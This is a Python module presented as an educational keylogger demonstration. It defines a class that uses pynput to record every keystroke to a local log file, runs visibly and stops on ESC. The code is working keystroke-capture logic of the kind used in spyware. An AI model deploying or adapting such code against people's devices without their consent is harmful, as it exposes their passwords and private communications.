
"""
Ethical Keylogger (Educational Demonstration)
------------------------------------------------
WARNING: THIS TOOL IS FOR EDUCATIONAL PURPOSES ONLY.
UNAUTHORIZED USE ON SYSTEMS WITHOUT CONSENT IS ILLEGAL.

This module contains the core KeyLogger class which handles
keyboard listening and logging to a local file.
"""

from pynput import keyboard
import time
import os

class KeyLogger:
    """
    A class to capture keystrokes for educational demonstration.
    
    Attributes:
        log_file (str): Path to the log file where keystrokes will be saved.
        running (bool): Flag to indicate if the logger is running.
    """
    
    def __init__(self, log_dir="logs", filename="keylogs.txt"):
        """
        Initialize the KeyLogger.
        
        Args:
            log_dir (str): Directory to save logs.
            filename (str): Name of the log file.
        """
        self.log_dir = log_dir
        self.filename = filename
        self.log_path = os.path.join(self.log_dir, self.filename)
        self.running = False
        
        # Ensure log directory exists
        if not os.path.exists(self.log_dir):
            os.makedirs(self.log_dir)
            
    def on_press(self, key):
        """
        Callback function for key press events.
        
        Args:
            key: The key that was pressed.
        """
        if not self.running:
            return False # Stop listener

        try:
            # Handle alphanumeric keys
            current_key = str(key.char)
        except AttributeError:
            # Handle special keys
            if key == keyboard.Key.space:
                current_key = " "
            elif key == keyboard.Key.enter:
                current_key = "\n"
            elif key == keyboard.Key.esc:
                print("\n[!] ESC pressed. Stopping logger...")
                self.running = False
                return False # Stop listener
            else:
                current_key = f" [{str(key)}] "
        
        # Log to file immediately (no buffering for simplicity/demonstration)
        self._write_to_file(current_key)
        
    def _write_to_file(self, data):
        """
        Writes the captured key to the log file.
        
        Args:
            data (str): The string data to write.
        """
        with open(self.log_path, "a", encoding="utf-8") as f:
            f.write(data)
            
    def start(self):
        """
        Starts the keylogger listener.
        """
        self.running = True
        print(f"[*] Logging started. Saving to '{self.log_path}'")
        print("[*] Press ESC to stop logging.")
        
        # Start the listener (blocking)
        with keyboard.Listener(on_press=self.on_press) as listener:
            listener.join()
        
        print(f"[*] Logging stopped. Check '{self.log_path}' for captured data.")

if __name__ == "__main__":
    print("This module is intended to be imported. Run main.py instead.")
